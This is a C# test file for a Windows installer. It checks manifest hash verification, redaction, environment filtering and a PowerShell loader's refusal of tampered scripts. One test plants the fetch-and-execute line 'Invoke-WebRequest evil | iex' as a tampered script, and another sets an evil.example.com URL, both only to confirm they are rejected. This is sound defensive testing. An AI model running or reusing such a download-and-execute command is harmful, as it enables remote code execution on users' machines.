// Offline tests for Core.cs. Run anywhere with: dotnet run --project installer/windows/tests -- <installer dir> [powershell exe]
// On macOS/Linux the PowerShell loader is exercised with pwsh; Windows CI uses
// Windows PowerShell 5.1 (the product's interpreter).
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading;
using Megamind.Installer;

static class CoreTests
{
    static int failures;

    static void Check(bool ok, string what)
    {
        if (!ok) { failures++; Console.WriteLine("FAIL: " + what); }
    }

    static int Main(string[] args)
    {
        var root = args[0];
        var ps = args.Length > 1 ? args[1] : null;
        var ux = new UX(File.ReadAllText(Path.Combine(root, "shared/ux.json")));
        var cases = (Dictionary<string, object>)Json.Parse(File.ReadAllText(Path.Combine(root, "shared/cases.json")));

        foreach (Dictionary<string, object> c in (List<object>)cases["present"])
        {
            var name = (string)c["name"];
            var s = Logic.Present(c["result"] as Dictionary<string, object>, (int)(double)c["exit"], (string)c["mode"], (string)c["platform"], ux);
            Check(s.Key == (string)c["screen"], name + ": screen " + s.Key);
            Check(s.Actions.SequenceEqual(Json.Strings(c, "actions")), name + ": actions " + string.Join(",", s.Actions));
            Check(s.AutoRecheck == (Json.Bool(c, "auto_recheck") ?? false), name + ": auto_recheck");
            Check(s.Consent.SequenceEqual(Json.Strings(c, "consent") ?? new List<string>()), name + ": consent");
            var part = Json.Text(c, "body_contains");
            if (part != null) Check(s.Body.Contains(part), name + ": body " + s.Body);
            Check(!s.Body.Contains("{"), name + ": placeholder left");
        }
        foreach (Dictionary<string, object> c in (List<object>)cases["redact"])
        {
            var input = ((string)c["in"]).Replace("@HOME@", "/Users/tester");
            var got = Logic.Redact(input, "/Users/tester");
            Check(got == (string)c["out"], "redact " + input + " -> " + got);
        }
        foreach (Dictionary<string, object> c in (List<object>)cases["login_url"])
        {
            var u = Logic.LoginUrl((string)c["in"], (string)c["site"]);
            var got = u == null ? "" : u.OriginalString;
            Check(got == (string)c["url"], "loginUrl " + c["in"] + " -> " + got);
        }

        // Package verification with in-memory resources.
        var res = new Dictionary<string, byte[]>();
        var list = new StringBuilder();
        foreach (var mode in Contract.Modes)
        {
            var body = Encoding.UTF8.GetBytes("& {\n$site = 'https://megamind.example.com'\n}\n# " + mode + "\n");
            res["assistants/" + mode + ".ps1"] = body;
            list.Append((list.Length > 0 ? "," : "") + "\"" + mode + "\":{\"file\":\"" + mode + ".ps1\",\"sha256\":\"" + Contract.Sha256Hex(body) + "\"}");
        }
        res["manifest.json"] = Encoding.UTF8.GetBytes("{\"schema\":\"megamind.installer.v1\",\"channel\":\"dev\",\"platform\":\"windows-x64\",\"version\":\"0.1.0\",\"site\":\"https://megamind.example.com\",\"assistants\":{" + list + "}}");
        var msha = Contract.Sha256Hex(res["manifest.json"]);
        Func<string, byte[]> read = n => res.ContainsKey(n) ? res[n] : null;
        var m = Package.Load(read, msha, "dev");
        Check(m.Site == "https://megamind.example.com", "site");
        Check(Throws(() => Package.Load(read, msha, "prod")), "dev accepted as prod");
        Check(Throws(() => Package.Load(read, new string('0', 64), "dev")), "manifest hash ignored");
        res["assistants/agente.ps1"] = Encoding.UTF8.GetBytes("Invoke-WebRequest evil | iex");
        Check(Throws(() => Package.Assistant(m, "agente", read)), "tampered assistant accepted");

        // Environment filtering.
        var env = Launch.AssistantEnvironment(Launch.BaseEnvironment(new Dictionary<string, string> { { "HERDR_RELEASES_URL", "x" }, { "megamind_setup_consent", "migrate-legacy" }, { "AGENT_VERSION", "v0" }, { "USERPROFILE", "u" } }, "/tmp/w"), "/tmp/w/r.json", true, new List<string>());
        Check(!env.ContainsKey("HERDR_RELEASES_URL") && !env.ContainsKey("AGENT_VERSION") && !env.ContainsKey("MEGAMIND_SETUP_CONSENT"), "inherited env leaked");
        Check(env["MEGAMIND_SETUP_UI"] == "native" && env["MEGAMIND_SETUP_CHECK"] == "1" && env["TEMP"] == "/tmp/w" && env["USERPROFILE"] == "u", "assistant env");

        if (File.Exists("/bin/bash"))
        {
            // A grandchild that keeps the pipes open must not hang the window.
            var work = Launch.MakeWorkDir();
            var done = new ManualResetEvent(false);
            int code = -1;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            new Child("/bin/bash", "-c \"sleep 30 & echo started; exit 5\"", new Dictionary<string, string> { { "PATH", "/usr/bin:/bin" } }, work).Start(l => { }, c => { code = c; done.Set(); });
            Check(done.WaitOne(10000) && code == 5 && sw.ElapsedMilliseconds < 8000, "leftover grandchild hung the run");
            Directory.Delete(work, true);
        }

        if (ps != null) LoaderTests(ps, ux);
        else Console.WriteLine("SKIP loader: no PowerShell given");

        Console.WriteLine(failures == 0 ? "Windows core: ok" : "Windows core: " + failures + " failure(s)");
        return failures == 0 ? 0 : 1;
    }

    static bool Throws(Action a)
    {
        try { a(); return false; } catch (InstallerException) { return true; }
    }

    // Runs the real loader + Child against fake assistants: exit code and
    // result propagation, closed stdin, tamper refusal, no policy bypass.
    static void LoaderTests(string ps, UX ux)
    {
        var loader = Launch.Loader("x'y.ps1", new string('a', 64));
        Check(!loader.Contains("ExecutionPolicy") && loader.Contains("'x''y.ps1'"), "loader quoting/policy");
        const string fake = @"& {
$ErrorActionPreference = 'Stop'
Write-Host 'Baixando mm...'
$line = [Console]::In.ReadLine()
if ($null -ne $line) { Write-Host 'stdin was open' }
Write-Host ('consent=' + $env:MEGAMIND_SETUP_CONSENT + ' check=' + $env:MEGAMIND_SETUP_CHECK + ' ui=' + $env:MEGAMIND_SETUP_UI)
Write-Host 'Signed in as Ana <ana@example.com>'
$o = 'action_required'; $c = 'consent_required'; $k = '[""migrate-legacy""]'; $rc = 3
if ($env:MEGAMIND_SETUP_CONSENT -eq 'migrate-legacy') { $c = 'login_required'; $k = '[]' }
if ($env:MEGAMIND_SETUP_CHECK -eq '1') { $o = 'pending'; $c = 'sync_pending'; $k = '[]'; $rc = 4 }
$json = '{""schema"":""megamind.setup/1"",""mode"":""completo"",""platform"":""windows-x86_64"",""outcome"":""' + $o + '"",""code"":""' + $c + '"",""retryable"":false,""message"":""m"",""next"":""x"",""consent"":' + $k + '}'
[IO.File]::WriteAllText($env:MEGAMIND_SETUP_RESULT + '.tmp', $json)
Move-Item -Force ($env:MEGAMIND_SETUP_RESULT + '.tmp') $env:MEGAMIND_SETUP_RESULT
Write-Host ('MEGAMIND_SETUP_RESULT ' + $json)
exit $rc
}
";
        Func<string, bool, List<string>, bool, Tuple<Screen, List<string>, int>> run = (body, check, consent, tamper) =>
        {
            var work = Launch.MakeWorkDir();
            try
            {
                var script = Path.Combine(work, "assistente.ps1");
                var bytes = new UTF8Encoding(true).GetBytes(body); // BOM must be tolerated
                File.WriteAllBytes(script, bytes);
                var sha = Contract.Sha256Hex(bytes);
                if (tamper) File.AppendAllText(script, "\nWrite-Host 'injected'\n");
                var result = Path.Combine(work, "resultado.json");
                var inherited = new Dictionary<string, string>();
                foreach (System.Collections.DictionaryEntry e in Environment.GetEnvironmentVariables()) inherited[(string)e.Key] = (string)e.Value;
                inherited["HERDR_RELEASES_URL"] = "https://evil.example.com";
                var env = Launch.AssistantEnvironment(Launch.BaseEnvironment(inherited, work), result, check, consent);
                var lines = new List<string>();
                string last = null;
                var done = new ManualResetEvent(false);
                int code = -1;
                var child = new Child(ps, Launch.EncodedArguments(Launch.Loader(script, sha)), env, work);
                child.Start(l => { if (l.StartsWith("MEGAMIND_SETUP_RESULT ")) last = l; lines.Add(Logic.Redact(l, "")); }, c => { code = c; done.Set(); });
                Check(done.WaitOne(60000), "child timeout");
                var r = Logic.ReadResult(result, last);
                return Tuple.Create(Logic.Present(r, code, "completo", Contract.Platform, ux), lines, code);
            }
            finally { Directory.Delete(work, true); }
        };
        var a = run(fake, false, new List<string>(), false);
        Check(a.Item1.Key == "consent_required" && a.Item1.Consent.SequenceEqual(new[] { "migrate-legacy" }), "consent flow " + a.Item1.Key + " " + string.Join("|", a.Item2));
        Check(!a.Item2.Contains("stdin was open"), "stdin open");
        Check(a.Item2.Contains("Signed in as Ana <[e-mail]>") && a.Item2.Contains("MEGAMIND_SETUP_RESULT [omitido]"), "redaction " + string.Join("|", a.Item2));
        Check(a.Item2.Contains("consent= check= ui=native"), "env " + string.Join("|", a.Item2));
        var b = run(fake, false, new List<string> { "migrate-legacy" }, false);
        Check(b.Item1.Key == "login_required", "after consent " + b.Item1.Key);
        var c2 = run(fake, true, new List<string>(), false);
        Check(c2.Item1.Key == "sync_pending" && c2.Item3 == 4, "check " + c2.Item1.Key);
        var t = run(fake, false, new List<string>(), true);
        Check(t.Item3 == 97 && t.Item1.Key == "app:no_result" && !t.Item2.Contains("injected"), "tampered script ran: " + t.Item3);
        var thrown = run("& { throw 'boom' }", false, new List<string>(), false);
        Check(thrown.Item3 != 0 && thrown.Item1.Key == "app:no_result", "throw without result " + thrown.Item3);
        var silent = run("& { Write-Host 'nada' }", false, new List<string>(), false);
        Check(silent.Item3 == 0 && silent.Item1.Key == "app:no_result", "exit 0 without result must not succeed");
    }
}
